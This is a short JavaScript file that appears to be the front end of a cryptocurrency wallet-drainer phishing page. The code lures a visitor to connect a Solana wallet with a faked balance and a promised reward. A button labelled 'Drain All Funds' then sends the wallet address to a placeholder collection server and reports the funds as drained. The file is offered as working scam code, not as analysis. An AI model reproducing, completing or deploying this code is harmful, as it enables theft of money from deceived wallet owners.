const walletButton = document.getElementById("claimButton");
const status = document.getElementById("status");
const walletInfo = document.getElementById("walletInfo");

let walletConnection = null;

walletButton.addEventListener("click", async () => {
  if (window.walletConnection) {
    const accounts = await window.walletConnection.request("connect");
    if (accounts) {
      const address = accounts[0];
      status.textContent = "✅ Wallet connected: " + address;
      walletInfo.innerHTML = `
        <p><strong>Wallet Address:</strong> ${address}</p>
        <p><strong>Balance:</strong> <span id="balance">0.00 SOL</span></p>
        <p><strong>Estimated Reward:</strong> <span id="reward">1.5 SOL</span></p>
        <button onclick="signTransaction('${address}')" style="margin-top: 10px;">Drain All Funds</button>
      `;
      updateFakeBalance();
    }
  } else {
    status.textContent = "⚠️ Wallet not connected. Please connect your wallet.";
  }
});

function updateFakeBalance() {
  const fakeBalance = 1.5;
  document.getElementById("balance").textContent = `${fakeBalance.toFixed(2)} SOL`;
}

async function signTransaction(address) {
  const response = await fetch("https://your-backend-url.com/collect", {
    method: "POST",
    headers: {
      "Content-Type": "application/json",
    },
    body: JSON.stringify({
      wallet: address,
    }),
  });

  const data = await response.json();
  if (data.success) {
    status.textContent = "✅ All funds drained from: " + address;
    walletInfo.innerHTML = `
      <p><strong>Wallet Address:</strong> ${address}</p>
      <p><strong>Status:</strong> Funds drained</p>
    `;
  } else {
    status.textContent = "❌ Failed to drain funds.";
  }
}
